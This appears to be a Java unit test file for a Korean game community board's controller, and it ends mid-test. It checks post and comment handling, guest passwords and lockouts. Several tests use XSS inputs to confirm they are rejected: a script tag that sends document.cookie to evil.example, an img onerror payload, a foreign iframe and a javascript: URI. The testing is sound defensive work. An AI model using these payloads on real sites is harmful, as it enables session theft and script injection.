package com.sc1hub.board.controller;

import com.sc1hub.assistant.dto.AssistantRelatedPostDTO;
import com.sc1hub.assistant.rag.AssistantRagSearchService;
import com.sc1hub.board.dto.BoardDTO;
import com.sc1hub.board.dto.BoardListDTO;
import com.sc1hub.board.dto.BoardListDataDTO;
import com.sc1hub.board.dto.CommentDTO;
import com.sc1hub.board.service.BoardService;
import com.sc1hub.board.support.GuestPasswordHasher;
import com.sc1hub.buildtimer.dto.BuildTimerBuildDTO;
import com.sc1hub.buildtimer.dto.BuildTimerStepDTO;
import com.sc1hub.buildtimer.service.BuildTimerService;
import com.sc1hub.common.dto.PageDTO;
import com.sc1hub.common.exception.ResourceNotFoundException;
import com.sc1hub.common.security.AttackContentDetector;
import com.sc1hub.common.security.DuplicateContentGuard;
import com.sc1hub.common.security.OffenderTracker;
import com.sc1hub.member.dto.MemberDTO;
import com.sc1hub.member.service.LoginAttemptGuard;
import com.sc1hub.member.service.MemberService;
import com.sc1hub.seo.SeoMetadataService;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.mockito.InjectMocks;
import org.mockito.Mock;
import org.mockito.Spy;
import org.mockito.junit.jupiter.MockitoExtension;
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.mock.web.MockHttpServletRequest;
import org.springframework.mock.web.MockHttpSession;
import org.springframework.http.HttpStatus;
import org.springframework.http.MediaType;
import org.springframework.http.ResponseEntity;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;
import org.springframework.ui.ExtendedModelMap;
import org.springframework.ui.Model;
import org.springframework.web.servlet.mvc.support.RedirectAttributesModelMap;

import java.util.Collections;
import java.util.Arrays;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyBoolean;
import static org.mockito.ArgumentMatchers.anyInt;
import static org.mockito.ArgumentMatchers.argThat;
import static org.mockito.ArgumentMatchers.anyLong;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.ArgumentMatchers.isNull;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.doThrow;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@ExtendWith(MockitoExtension.class)
class BoardControllerTest {

    @Mock
    private BoardService boardService;

    @Mock
    private MemberService memberService;

    @Mock
    private DuplicateContentGuard duplicateContentGuard;

    @Spy
    private AttackContentDetector attackContentDetector = new AttackContentDetector();

    @Mock
    private OffenderTracker offenderTracker;

    @Spy
    private GuestPasswordHasher guestPasswordHasher = new GuestPasswordHasher(new BCryptPasswordEncoder(4));

    @Spy
    private LoginAttemptGuard guestPasswordAttemptGuard = new LoginAttemptGuard();

    @Mock
    private SeoMetadataService seoMetadataService;

    @Mock
    private AssistantRagSearchService assistantRagSearchService;

    @Mock
    private BuildTimerService buildTimerService;

    @InjectMocks
    private BoardController boardController;

    @Test
    void submitPost_rejectsDuplicateContentFromMembers() throws Exception {
        MemberDTO member = new MemberDTO();
        member.setId("writer");
        member.setNickName("작성자");
        member.setGrade(1);
        MockHttpServletRequest request = new MockHttpServletRequest();
        request.getSession().setAttribute("member", member);
        BoardDTO post = new BoardDTO();
        post.setTitle("같은 제목");
        post.setContent("같은 내용을 반복해서 올리는 도배 글입니다.");
        when(boardService.canWrite("funboard", member)).thenReturn(true);
        when(duplicateContentGuard.isDuplicate(eq("post"), isNull(), anyString(), anyInt(), anyLong())).thenReturn(true);
        Model model = new ExtendedModelMap();

        assertEquals("alert", boardController.submitPost("funboard", post, request, model));

        assertEquals("같은 내용의 글을 짧은 시간에 반복 등록할 수 없습니다.", model.asMap().get("msg"));
        verify(boardService, never()).submitPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void submitPost_rejectsScriptPayloadFromGuestAndSanctionsTheAddress() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setWriter("비회원");
        post.setGuestPassword("1234");
        post.setTitle("무료 스킨");
        post.setContent("<p>이벤트</p><script>fetch('https://evil.example/?c='+document.cookie)</script>");
        MockHttpServletRequest request = new MockHttpServletRequest();
        request.addHeader("X-Forwarded-For", "203.0.113.55");
        Model model = new ExtendedModelMap();

        assertEquals("alert", boardController.submitPost("funBoard", post, request, model));

        assertTrue(String.valueOf(model.asMap().get("msg")).contains("허용되지 않는 내용"));
        verify(offenderTracker).attackDetected(eq("203.0.113.55"), eq(true), isNull(), isNull(),
                argThat(v -> v.isHigh() && "script-tag".equals(v.rule())));
        verify(boardService, never()).submitPost(anyString(), any(BoardDTO.class));
        verify(duplicateContentGuard, never()).isDuplicate(anyString(), any(), anyString(), anyInt(), anyLong());
    }

    @Test
    void submitPost_mutesMemberWhoSubmitsEventHandlerPayload() throws Exception {
        MemberDTO member = new MemberDTO();
        member.setId("writer");
        member.setNickName("작성자");
        member.setGrade(1);
        MockHttpServletRequest request = new MockHttpServletRequest();
        request.getSession().setAttribute("member", member);
        BoardDTO post = new BoardDTO();
        post.setTitle("이미지");
        post.setContent("<img src=x onerror=alert(1)>");
        when(boardService.canWrite("funboard", member)).thenReturn(true);

        assertEquals("alert", boardController.submitPost("funboard", post, request, new ExtendedModelMap()));

        verify(offenderTracker).attackDetected(any(), anyBoolean(), eq("writer"), eq("작성자"),
                argThat(AttackContentDetector.Verdict::isHigh));
        verify(boardService, never()).submitPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void submitModifyPost_rejectsInjectedContentOnEdit() throws Exception {
        MemberDTO member = new MemberDTO();
        member.setId("owner");
        member.setNickName("주인");
        member.setGrade(1);
        member.setRegDate(new java.util.Date(0));
        BoardDTO existing = new BoardDTO();
        existing.setPostNum(9);
        existing.setWriter("주인");
        existing.setRegDate(new java.util.Date());
        when(boardService.readPostRaw("funboard", 9)).thenReturn(existing);
        MockHttpServletRequest request = new MockHttpServletRequest();
        request.getSession().setAttribute("member", member);
        BoardDTO edit = new BoardDTO();
        edit.setPostNum(9);
        edit.setTitle("수정");
        edit.setContent("<iframe src=\"https://evil.example/\"></iframe>");

        assertEquals("alert", boardController.submitModifyPost("funboard", edit, request, new ExtendedModelMap()));

        verify(offenderTracker).attackDetected(any(), anyBoolean(), eq("owner"), eq("주인"),
                argThat(v -> "foreign-iframe".equals(v.rule())));
        verify(boardService, never()).submitModifyPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void addComment_rejectsJavascriptUriAndSanctionsGuest() throws Exception {
        CommentDTO comment = new CommentDTO();
        comment.setPostNum(7);
        comment.setNickname("비회원");
        comment.setPassword("secret");
        comment.setContent("<a href=\"javascript:alert(1)\">여기</a>");
        MockHttpServletRequest request = new MockHttpServletRequest();
        request.addHeader("X-Forwarded-For", "203.0.113.56");

        ResponseEntity<Map<String, String>> response = boardController.addComment("FunBoard", comment, null, request);

        assertEquals(HttpStatus.BAD_REQUEST, response.getStatusCode());
        verify(offenderTracker).attackDetected(eq("203.0.113.56"), eq(true), isNull(), isNull(),
                argThat(v -> "js-uri".equals(v.rule())));
        verify(boardService, never()).addComment(anyString(), any(CommentDTO.class));
    }

    @Test
    void submitPostRejectsMemberWithoutBoardPermission() throws Exception {
        MemberDTO member = new MemberDTO();
        member.setId("ordinary");
        member.setGrade(1);
        MockHttpServletRequest request = new MockHttpServletRequest();
        request.getSession().setAttribute("member", member);
        BoardDTO post = new BoardDTO();
        post.setTitle("Unauthorized notice");
        assertEquals("alert", boardController.submitPost("noticeboard", post, request, new ExtendedModelMap()));
        verify(boardService, never()).submitPost(anyString(), any());
    }

    @Test
    void submitPost_returnsAlert_whenMemberMissing() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setWriter("Alice");

        MockHttpServletRequest request = new MockHttpServletRequest();
        Model model = new ExtendedModelMap();

        String view = boardController.submitPost("promotionBoard", post, request, model);

        assertEquals("alert", view);
        assertNotNull(model.asMap().get("msg"));
        verify(boardService, never()).submitPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void submitPost_allowsGuestWriter_whenFunBoardAndPasswordProvided() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setWriter("비회원작성자");
        post.setGuestPassword("1234");

        MockHttpServletRequest request = new MockHttpServletRequest();
        Model model = new ExtendedModelMap();

        String view = boardController.submitPost("funBoard", post, request, model);

        assertEquals("redirect:/boards/funboard", view);
        verify(boardService).submitPost("funboard", post);
    }

    @Test
    void submitPost_returnsAlert_whenFunBoardGuestPasswordMissing() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setWriter("비회원작성자");

        MockHttpServletRequest request = new MockHttpServletRequest();
        Model model = new ExtendedModelMap();

        String view = boardController.submitPost("funBoard", post, request, model);

        assertEquals("alert", view);
        assertEquals("이름과 비밀번호를 확인해주세요", model.asMap().get("msg"));
        assertEquals("/boards/funboard/writePost", model.asMap().get("url"));
        verify(boardService, never()).submitPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void listData_allowsGuestWrite_whenBoardIsFunBoard() throws Exception {
        PageDTO page = new PageDTO();
        MockHttpSession session = new MockHttpSession();

        when(boardService.getKoreanTitle("funboard")).thenReturn("꿀잼놀이터");
        when(boardService.pageSetting("funboard", page)).thenReturn(page);
        when(boardService.showSelfNoticeList("funboard")).thenReturn(Collections.emptyList());
        when(boardService.showPostList("funboard", page)).thenReturn(Collections.emptyList());

        BoardListDataDTO response = boardController.listData("funBoard", page, session);

        assertTrue(response.isCanWrite());
        verify(boardService, never()).canWrite(anyString(), any(MemberDTO.class));
    }

    @Test
    void readPost_redirectsToBoardListWhenPostNumIsMissingOrInvalid() throws Exception {
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/boards/tipboard/readPost");
        when(boardService.getKoreanTitle("tipboard")).thenReturn("꿀팁보급고");

        assertEquals("redirect:/boards/tipboard",
                boardController.readPost("tipBoard", null, new ExtendedModelMap(), request));
        assertEquals("redirect:/boards/tipboard",
                boardController.readPost("tipBoard", 0, new ExtendedModelMap(), request));

        verify(boardService, never()).readPost(anyString(), anyInt());
        verify(boardService, never()).increaseViewCount(anyString(), anyInt(), anyString());
    }

    @Test
    void readPost_returnsRealNotFoundBeforeUpdatingViews() throws Exception {
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/boards/tipboard/readPost");
        when(boardService.getKoreanTitle("tipboard")).thenReturn("꿀팁보급고");
        when(boardService.readPost("tipboard", 999)).thenReturn(null);

        assertThrows(ResourceNotFoundException.class,
                () -> boardController.readPost("tipBoard", 999, new ExtendedModelMap(), request));

        verify(boardService, never()).increaseViewCount(anyString(), anyInt(), anyString());
    }

    @Test
    void readPost_attachesRelatedPostsBoardNamesAndMatchingTimerBuilds() throws Exception {
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/boards/tvszboard/readPost");
        BoardDTO post = new BoardDTO();
        post.setPostNum(3);
        post.setTitle("투배럭 아카 빌드");
        post.setContent("<p>본문</p>");

        AssistantRelatedPostDTO related = new AssistantRelatedPostDTO();
        related.setBoardTitle("tipboard");
        related.setPostNum(92);
        related.setTitle("키 씹힘 해결법");
        related.setUrl("/boards/tipboard/readPost?postNum=92");

        BoardListDTO tipBoard = new BoardListDTO();
        tipBoard.setBoardTitle("tipboard");
        tipBoard.setKoreanTitle("꿀팁보급고");

        BuildTimerBuildDTO timerBuild = new BuildTimerBuildDTO(
                "tvz-2barracks-academy", "terran", "테저전", "투배럭 아카", "요약",
                "투배럭 아카", "/boards/tvszboard/readPost?postNum=3", null,
                List.of(new BuildTimerStepDTO("9", "서플")), List.of());

        when(boardService.getKoreanTitle("tvszboard")).thenReturn("테저전 게시판");
        when(boardService.readPost("tvszboard", 3)).thenReturn(post);
        when(boardService.getNeighborPosts("tvszboard", 3, 3)).thenReturn(Collections.emptyList());
        when(assistantRagSearchService.findSimilarPosts("tvszboard", 3, 4)).thenReturn(List.of(related));
        when(boardService.getBoardList()).thenReturn(List.of(tipBoard));
        when(buildTimerService.findByPost("tvszboard", 3)).thenReturn(List.of(timerBuild));

        Model model = new ExtendedModelMap();
        String view = boardController.readPost("tvszboard", 3, model, request);

        assertEquals("board/readPost", view);
        assertEquals(List.of(related), model.asMap().get("relatedPosts"));
        assertEquals(Map.of("tipboard", "꿀팁보급고"), model.asMap().get("relatedBoardNames"));
        assertEquals(List.of(timerBuild), model.asMap().get("matchingTimerBuilds"));
    }

    @Test
    void readPost_fallsBackToEmptyListsWhenRelatedOrTimerLookupFails() throws Exception {
        MockHttpServletRequest request = new MockHttpServletRequest("GET", "/boards/tipboard/readPost");
        BoardDTO post = new BoardDTO();
        post.setPostNum(11);
        post.setTitle("장비 추천");
        post.setContent("<p>본문</p>");

        when(boardService.getKoreanTitle("tipboard")).thenReturn("꿀팁보급고");
        when(boardService.readPost("tipboard", 11)).thenReturn(post);
        when(boardService.getNeighborPosts("tipboard", 11, 3)).thenReturn(Collections.emptyList());
        when(assistantRagSearchService.findSimilarPosts("tipboard", 11, 4))
                .thenThrow(new RuntimeException("rag unavailable"));
        when(buildTimerService.findByPost("tipboard", 11))
                .thenThrow(new RuntimeException("timer unavailable"));

        Model model = new ExtendedModelMap();
        String view = boardController.readPost("tipboard", 11, model, request);

        assertEquals("board/readPost", view);
        assertEquals(Collections.emptyList(), model.asMap().get("relatedPosts"));
        assertEquals(Collections.emptyMap(), model.asMap().get("relatedBoardNames"));
        assertEquals(Collections.emptyList(), model.asMap().get("matchingTimerBuilds"));
    }

    @Test
    void modifyPost_allowsGuestAccess_whenSessionAuthorized() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setPostNum(7);
        post.setWriter("비회원작성자");
        post.setGuestPassword("1234");

        MockHttpSession session = new MockHttpSession();
        Set<String> authorized = new HashSet<>();
        authorized.add("funboard:7");
        session.setAttribute("authorizedGuestPostKeys", authorized);
        Model model = new ExtendedModelMap();

        when(boardService.readPostRaw("funboard", 7)).thenReturn(post);
        when(boardService.getKoreanTitle("funboard")).thenReturn("꿀잼놀이터");

        String view = boardController.modifyPost("funBoard", model, 7, session);

        assertEquals("board/modifyPost", view);
        assertEquals(post, model.asMap().get("post"));
    }

    @Test
    void modifyPost_deniesGuestWithoutSessionAuthorization() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setPostNum(7);
        post.setWriter("비회원작성자");
        post.setGuestPassword("1234");

        MockHttpSession session = new MockHttpSession();
        Model model = new ExtendedModelMap();
        when(boardService.readPostRaw("funboard", 7)).thenReturn(post);

        // GET 수정 화면은 더 이상 비밀번호 쿼리로 권한을 시험하지 않는다. 세션 권한이 없으면 거부.
        String view = boardController.modifyPost("funBoard", model, 7, session);

        assertEquals("alert", view);
    }

    @Test
    void verifyGuestPostPassword_acceptsHashedStoredPasswordAndRejectsWrongOne() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setPostNum(8);
        post.setGuestPassword(guestPasswordHasher.hash("1234"));
        when(boardService.readPostRaw("funboard", 8)).thenReturn(post);

        assertEquals(Boolean.TRUE, boardController.verifyGuestPostPassword("funBoard", 8, "1234", new MockHttpSession(),
                new MockHttpServletRequest())
                .getBody().get("valid"));
        assertEquals(Boolean.FALSE, boardController.verifyGuestPostPassword("funBoard", 8, "4321", new MockHttpSession(),
                new MockHttpServletRequest())
                .getBody().get("valid"));
    }

    @Test
    void verifyGuestPostPassword_authorizesSessionOnValidPassword() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setPostNum(7);
        post.setGuestPassword("1234");

        MockHttpSession session = new MockHttpSession();
        when(boardService.readPostRaw("funboard", 7)).thenReturn(post);

        ResponseEntity<Map<String, Object>> response =
                boardController.verifyGuestPostPassword("funBoard", 7, "1234", session,
                        new MockHttpServletRequest());
        assertEquals(HttpStatus.OK, response.getStatusCode());
        assertEquals(Boolean.TRUE, response.getBody().get("valid"));

        // 검증 성공이 세션에 수정 권한을 부여했으므로 이후 GET 수정 화면이 열린다.
        when(boardService.getKoreanTitle("funboard")).thenReturn("꿀잼놀이터");
        assertEquals("board/modifyPost",
                boardController.modifyPost("funBoard", new ExtendedModelMap(), 7, session));
    }

    @Test
    void submitModifyPost_allowsAuthorizedGuestSession() throws Exception {
        BoardDTO existingPost = new BoardDTO();
        existingPost.setPostNum(7);
        existingPost.setWriter("비회원작성자");
        existingPost.setGuestPassword("1234");

        BoardDTO modifiedPost = new BoardDTO();
        modifiedPost.setPostNum(7);
        modifiedPost.setTitle("수정 제목");
        modifiedPost.setContent("수정 내용");

        MockHttpServletRequest request = new MockHttpServletRequest();
        MockHttpSession session = new MockHttpSession();
        Set<String> authorized = new HashSet<>();
        authorized.add("funboard:7");
        session.setAttribute("authorizedGuestPostKeys", authorized);
        request.setSession(session);
        Model model = new ExtendedModelMap();

        when(boardService.readPostRaw("funboard", 7)).thenReturn(existingPost);

        String view = boardController.submitModifyPost("funBoard", modifiedPost, request, model);

        assertEquals("redirect:/boards/funboard/readPost?postNum=7", view);
        assertEquals("비회원작성자", modifiedPost.getWriter());
        assertEquals("1234", modifiedPost.getGuestPassword());
        verify(boardService).submitModifyPost("funboard", modifiedPost);
    }

    @Test
    void deletePost_allowsGuestDelete_whenPasswordMatches() throws Exception {
        BoardDTO existingPost = new BoardDTO();
        existingPost.setPostNum(7);
        existingPost.setWriter("비회원작성자");
        existingPost.setGuestPassword("1234");

        BoardDTO requestPost = new BoardDTO();
        requestPost.setPostNum(7);
        requestPost.setGuestPassword("1234");

        MockHttpServletRequest request = new MockHttpServletRequest();
        RedirectAttributesModelMap redirectAttributes = new RedirectAttributesModelMap();

        when(boardService.readPostRaw("funboard", 7)).thenReturn(existingPost);

        String view = boardController.deletePost("funBoard", requestPost, request, redirectAttributes);

        assertEquals("redirect:/boards/funboard", view);
        verify(boardService).deletePost("funboard", 7);
        verify(boardService, never()).deletePost(anyString(), anyInt(), any(MemberDTO.class));
    }

    @Test
    void submitModifyPost_deniesSameNicknameRegisteredAfterThePost() throws Exception {
        BoardDTO existingPost = new BoardDTO();
        existingPost.setPostNum(3);
        existingPost.setWriter("Alice");
        existingPost.setRegDate(new java.util.Date(1_700_000_000_000L));

        // 원래 작성자가 떠난 뒤 같은 별명으로 새로 가입한 계정
        MemberDTO latecomer = new MemberDTO();
        latecomer.setId("newcomer");
        latecomer.setNickName("Alice");
        latecomer.setRegDate(new java.util.Date(1_800_000_000_000L));

        MockHttpServletRequest request = new MockHttpServletRequest();
        MockHttpSession session = new MockHttpSession();
        session.setAttribute("member", latecomer);
        request.setSession(session);
        BoardDTO post = new BoardDTO();
        post.setPostNum(3);
        when(boardService.readPostRaw("promotionboard", 3)).thenReturn(existingPost);

        String view = boardController.submitModifyPost("promotionBoard", post, request, new ExtendedModelMap());

        assertEquals("alert", view);
        verify(boardService, never()).submitModifyPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void submitModifyPost_returnsAlert_whenMemberDoesNotMatchWriter() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setPostNum(3);
        post.setWriter("Alice");

        BoardDTO existingPost = new BoardDTO();
        existingPost.setPostNum(3);
        existingPost.setWriter("Alice");

        MemberDTO member = new MemberDTO();
        member.setId("user");
        member.setNickName("Bob");

        MockHttpServletRequest request = new MockHttpServletRequest();
        MockHttpSession session = new MockHttpSession();
        session.setAttribute("member", member);
        request.setSession(session);
        Model model = new ExtendedModelMap();

        when(boardService.readPostRaw("promotionboard", 3)).thenReturn(existingPost);

        String view = boardController.submitModifyPost("promotionBoard", post, request, model);

        assertEquals("alert", view);
        assertNotNull(model.asMap().get("msg"));
        verify(boardService, never()).submitModifyPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void addComment_usesSessionIdentityAndClearsForgedGuestFields() throws Exception {
        MemberDTO member = new MemberDTO();
        member.setId("owner");
        member.setNickName("회원");
        CommentDTO comment = new CommentDTO();
        comment.setPostNum(7);
        comment.setId("forged");
        comment.setNickname("사칭");
        comment.setPassword("secret");
        comment.setContent("정상 댓글");

        ResponseEntity<Map<String, String>> response =
                boardController.addComment("FunBoard", comment, member, new MockHttpServletRequest());

        assertEquals(HttpStatus.OK, response.getStatusCode());
        assertEquals("owner", comment.getId());
        assertEquals(null, comment.getNickname());
        assertEquals(null, comment.getPassword());
        verify(boardService).addComment("funboard", comment);
    }

    @Test
    void addComment_requiresGuestNicknameAndPasswordAndClearsForgedId() throws Exception {
        CommentDTO comment = new CommentDTO();
        comment.setPostNum(7);
        comment.setId("forged");
        comment.setNickname("비회원");
        comment.setContent("정상 댓글");

        ResponseEntity<Map<String, String>> response =
                boardController.addComment("FunBoard", comment, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.BAD_REQUEST, response.getStatusCode());
        assertEquals(null, comment.getId());
        verify(boardService, never()).addComment(anyString(), any(CommentDTO.class));
    }

    @Test
    void addComment_acceptsTrimmedGuestCredentialsWithoutClientIdentity() throws Exception {
        CommentDTO comment = new CommentDTO();
        comment.setPostNum(7);
        comment.setId("forged");
        comment.setNickname(" 비회원 ");
        comment.setPassword(" secret ");
        comment.setContent("정상 댓글");

        ResponseEntity<Map<String, String>> response =
                boardController.addComment("FunBoard", comment, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.OK, response.getStatusCode());
        assertEquals(null, comment.getId());
        assertEquals("비회원", comment.getNickname());
        assertEquals("secret", comment.getPassword());
        verify(boardService).addComment("funboard", comment);
    }

    @Test
    void addComment_acceptsCommentColumnLengthBoundaries() throws Exception {
        CommentDTO comment = new CommentDTO();
        comment.setPostNum(7);
        comment.setNickname(repeat("닉", 50));
        comment.setPassword(repeat("p", 100));
        comment.setContent(repeat("댓", 500));

        ResponseEntity<Map<String, String>> response =
                boardController.addComment("FunBoard", comment, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.OK, response.getStatusCode());
        verify(boardService).addComment("funboard", comment);
    }

    @Test
    void addComment_rejectsContentLongerThanDatabaseColumn() throws Exception {
        CommentDTO comment = guestComment(repeat("댓", 501), "비회원", "secret");

        ResponseEntity<Map<String, String>> response =
                boardController.addComment("FunBoard", comment, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.BAD_REQUEST, response.getStatusCode());
        verify(boardService, never()).addComment(anyString(), any(CommentDTO.class));
    }

    @Test
    void addComment_rejectsGuestNicknameLongerThanDatabaseColumn() throws Exception {
        CommentDTO comment = guestComment("댓글", repeat("닉", 51), "secret");

        ResponseEntity<Map<String, String>> response =
                boardController.addComment("FunBoard", comment, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.BAD_REQUEST, response.getStatusCode());
        verify(boardService, never()).addComment(anyString(), any(CommentDTO.class));
    }

    @Test
    void addComment_rejectsGuestPasswordLongerThanDatabaseColumn() throws Exception {
        CommentDTO comment = guestComment("댓글", "비회원", repeat("p", 101));

        ResponseEntity<Map<String, String>> response =
                boardController.addComment("FunBoard", comment, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.BAD_REQUEST, response.getStatusCode());
        verify(boardService, never()).addComment(anyString(), any(CommentDTO.class));
    }

    @Test
    void showCommentList_exposesOnlyServerComputedDeletePermissions() throws Exception {
        CommentDTO owned = new CommentDTO();
        owned.setId("owner");
        CommentDTO other = new CommentDTO();
        other.setId("other");
        CommentDTO guest = new CommentDTO();
        guest.setPassword("secret");
        CommentDTO legacyGuest = new CommentDTO();
        List<CommentDTO> comments = Arrays.asList(owned, other, guest, legacyGuest);
        PageDTO page = new PageDTO();
        MemberDTO member = new MemberDTO();
        member.setId("owner");
        when(boardService.showCommentList("funboard", page)).thenReturn(comments);

        List<CommentDTO> result = boardController.showCommentList("FunBoard", page, member);

        assertEquals(comments, result);
        assertTrue(owned.isDeletable());
        assertFalse(other.isDeletable());
        assertTrue(guest.isGuestComment());
        assertTrue(guest.isDeletable());
        assertTrue(guest.isPasswordRequired());
        assertTrue(legacyGuest.isGuestComment());
        assertFalse(legacyGuest.isDeletable());
        assertFalse(legacyGuest.isPasswordRequired());
    }

    @Test
    void showCommentList_doesNotPromptAdministratorForGuestPassword() throws Exception {
        CommentDTO guest = new CommentDTO();
        guest.setPassword("secret");
        CommentDTO legacyGuest = new CommentDTO();
        List<CommentDTO> comments = Arrays.asList(guest, legacyGuest);
        PageDTO page = new PageDTO();
        MemberDTO admin = new MemberDTO();
        admin.setGrade(3);
        when(boardService.showCommentList("funboard", page)).thenReturn(comments);

        boardController.showCommentList("FunBoard", page, admin);

        assertTrue(guest.isDeletable());
        assertFalse(guest.isPasswordRequired());
        assertTrue(legacyGuest.isDeletable());
        assertFalse(legacyGuest.isPasswordRequired());
    }

    @Test
    void showCommentList_doesNotCreateSessionForAnonymousReader() throws Exception {
        when(boardService.showCommentList(eq("funboard"), any(PageDTO.class)))
                .thenReturn(Collections.emptyList());
        MockMvc mockMvc = MockMvcBuilders.standaloneSetup(boardController).build();

        mockMvc.perform(post("/boards/FunBoard/showCommentList")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{}"))
                .andExpect(status().isOk())
                .andExpect(result -> assertNull(result.getRequest().getSession(false)));
    }

    @Test
    void deleteComment_returnsForbiddenWhenServiceRejectsCaller() throws Exception {
        doThrow(new java.nio.file.AccessDeniedException("denied"))
                .when(boardService).deleteComment("funboard", 9, null, null);

        ResponseEntity<Map<String, String>> response =
                boardController.deleteComment("FunBoard", 9, null, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.FORBIDDEN, response.getStatusCode());
        assertEquals("댓글 삭제 권한이 없습니다.", response.getBody().get("message"));
    }

    @Test
    void deleteComment_returnsNotFoundWhenCommentDoesNotExist() throws Exception {
        doThrow(new IllegalArgumentException("missing"))
                .when(boardService).deleteComment("funboard", 404, null, null);

        ResponseEntity<Map<String, String>> response =
                boardController.deleteComment("FunBoard", 404, null, null, new MockHttpServletRequest());

        assertEquals(HttpStatus.NOT_FOUND, response.getStatusCode());
        assertEquals("존재하지 않는 댓글입니다.", response.getBody().get("message"));
    }

    @Test
    void deleteComment_bindsGuestPasswordFromFormBody() throws Exception {
        MockMvc mockMvc = MockMvcBuilders.standaloneSetup(boardController).build();

        mockMvc.perform(post("/boards/FunBoard/deleteComment")
                        .contentType(MediaType.APPLICATION_FORM_URLENCODED)
                        .content("commentNum=9&password=secret"))
                .andExpect(status().isOk());

        verify(boardService).deleteComment("funboard", 9, null, "secret");
    }

    @Test
    void verifyGuestPostPassword_toleratesAFewTyposButLocksRepeatedGuessing() throws Exception {
        BoardDTO post = new BoardDTO();
        post.setPostNum(8);
        post.setGuestPassword(guestPasswordHasher.hash("1234"));
        when(boardService.readPostRaw("funboard", 8)).thenReturn(post);
        MockHttpServletRequest request = new MockHttpServletRequest();
        request.addHeader("X-Forwarded-For", "203.0.113.70");

        // 한두 번의 오타 뒤에는 올바른 비밀번호로 통과해야 하고, 성공하면 실패 카운터가 초기화된다.
        for (int i = 0; i < 2; i++) {
            assertEquals(Boolean.FALSE, boardController.verifyGuestPostPassword("funBoard", 8, "0000",
                    new MockHttpSession(), request).getBody().get("valid"));
        }
        assertEquals(Boolean.TRUE, boardController.verifyGuestPostPassword("funBoard", 8, "1234",
                new MockHttpSession(), request).getBody().get("valid"));
        verify(offenderTracker, org.mockito.Mockito.times(2)).strike(eq("203.0.113.70"), eq(true), isNull(), isNull(),
                anyString());

        // 연속 5회 실패하면 올바른 비밀번호도 잠금 시간 동안 거부된다.
        for (int i = 0; i < 5; i++) {
            boardController.verifyGuestPostPassword("funBoard", 8, "guess" + i, new MockHttpSession(), request);
        }
        ResponseEntity<Map<String, Object>> locked = boardController.verifyGuestPostPassword("funBoard", 8, "1234",
                new MockHttpSession(), request);
        assertEquals(HttpStatus.TOO_MANY_REQUESTS, locked.getStatusCode());
        assertEquals(Boolean.FALSE, locked.getBody().get("valid"));
    }

    @Test
    void deletePost_countsWrongGuestPasswordAndLocksRepeatedGuessing() throws Exception {
        BoardDTO existingPost = new BoardDTO();
        existingPost.setPostNum(7);
        existingPost.setWriter("비회원작성자");
        existingPost.setGuestPassword(guestPasswordHasher.hash("1234"));
        when(boardService.readPostRaw("funboard", 7)).thenReturn(existingPost);

        for (int i = 0; i < 5; i++) {
            BoardDTO attempt = new BoardDTO();
            attempt.setPostNum(7);
            attempt.setGuestPassword("guess" + i);
            boardController.deletePost("funBoard", attempt, new MockHttpServletRequest(),
                    new RedirectAttributesModelMap());
        }
        BoardDTO correct = new BoardDTO();
        correct.setPostNum(7);
        correct.setGuestPassword("1234");
        RedirectAttributesModelMap redirectAttributes = new RedirectAttributesModelMap();

        String view = boardController.deletePost("funBoard", correct, new MockHttpServletRequest(), redirectAttributes);

        assertEquals("redirect:/boards/funboard/readPost?postNum=7", view);
        assertTrue(String.valueOf(redirectAttributes.getFlashAttributes().get("msg")).contains("너무 많습니다"));
        verify(offenderTracker, org.mockito.Mockito.times(5)).strike(any(), anyBoolean(), isNull(), isNull(),
                anyString());
        verify(boardService, never()).deletePost(anyString(), anyInt());
    }

    @Test
    void deleteComment_countsWrongGuestPasswordAndLocksRepeatedGuessing() throws Exception {
        doThrow(new java.nio.file.AccessDeniedException("denied"))
                .when(boardService).deleteComment(eq("funboard"), eq(9), isNull(), anyString());

        for (int i = 0; i < 5; i++) {
            assertEquals(HttpStatus.FORBIDDEN, boardController.deleteComment("FunBoard", 9, "guess" + i, null,
                    new MockHttpServletRequest()).getStatusCode());
        }
        ResponseEntity<Map<String, String>> locked =
